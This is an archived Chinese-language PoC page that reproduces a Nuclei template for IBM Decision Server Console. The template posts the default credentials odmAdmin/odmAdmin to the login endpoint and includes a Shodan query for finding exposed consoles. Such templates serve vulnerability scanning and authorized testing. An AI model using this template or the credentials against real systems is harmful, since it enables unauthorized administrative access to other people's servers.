---
title: 'ibm-dsc-default-login: IBM Decision Server Console - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ibm-dsc-default-login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dsc-default-login.yaml
biupoc_url: https://poc.biu.life/ti/_IZAKvQgJGpuyhv0HyfUpxY7YBywSVUX6E2A8OgbArKrCi4IFuIZDUXY8MJK_E1rflRHQ5FvVTE1FIQ_YC5yGTiM62nUBPSyVgMFxfExTVJxqZJD
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dsc-default-login.yaml
---

# ibm-dsc-default-login: IBM Decision Server Console - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_IZAKvQgJGpuyhv0HyfUpxY7YBywSVUX6E2A8OgbArKrCi4IFuIZDUXY8MJK_E1rflRHQ5FvVTE1FIQ_YC5yGTiM62nUBPSyVgMFxfExTVJxqZJD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ibm-dsc-default-login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ibm-dsc-default-login

info:
  name: IBM Decision Server Console - Default Login
  author: DhiyaneshDK
  severity: high
  reference:
    - https://www.ibm.com/docs/en/odm/8.8.0?topic=center-overview-decision
  metadata:
    verified: true
    max-request: 1
    shodan-query: "title:\"Rule Execution Server\""
  tags: ibm,default-login,decision-server,vuln

http:
  - raw:
      - |
        POST /res/j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        j_username={{username}}&j_password={{password}}

    host-redirects: true
    max-redirects: 3

    attack: pitchfork
    payloads:
      username:
        - odmAdmin
      password:
        - odmAdmin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "odmAdmin"
          - "Sign Out"
          - "Diagnostics"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009af09323d2ca2ad5bc490965eba9b5e1a40f8ac39dfafc27e50043a616ef21e502202e129871a3e0be61e15fcc1f92bfd119c62a51c30a3db5050cb3f7ba940945a2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ibm-dsc-default-login-ibm-decision-server-console-default-login.yaml`](../../pocs/2025/2025_ibm-dsc-default-login-ibm-decision-server-console-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dsc-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dsc-default-login.yaml
